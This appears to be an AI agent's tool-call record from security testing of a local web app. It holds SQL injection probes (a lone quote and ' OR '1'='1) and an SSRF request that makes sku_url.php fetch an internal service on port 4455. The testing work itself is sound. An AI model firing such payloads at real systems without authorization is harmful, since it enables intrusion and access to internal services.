# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_baseline","params":{"form":{"search":"TRF123"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"搜索功能正常输入基线","tool_name":"do_http_request"},{"identifier":"search_quote","params":{"form":{"search":"'"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"单引号探测 SQL 错误回显","tool_name":"do_http_request"},{"identifier":"search_or_true","params":{"form":{"search":"' OR '1'='1"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"布尔真值载荷对比返回行数","tool_name":"do_http_request"},{"identifier":"ssrf_transfer_param","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=TRF123"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"探测内部 /sku_transfer 是否支持查询参数","tool_name":"do_http_request"}],"identifier":"probe_search_and_ssrf_params"}
```

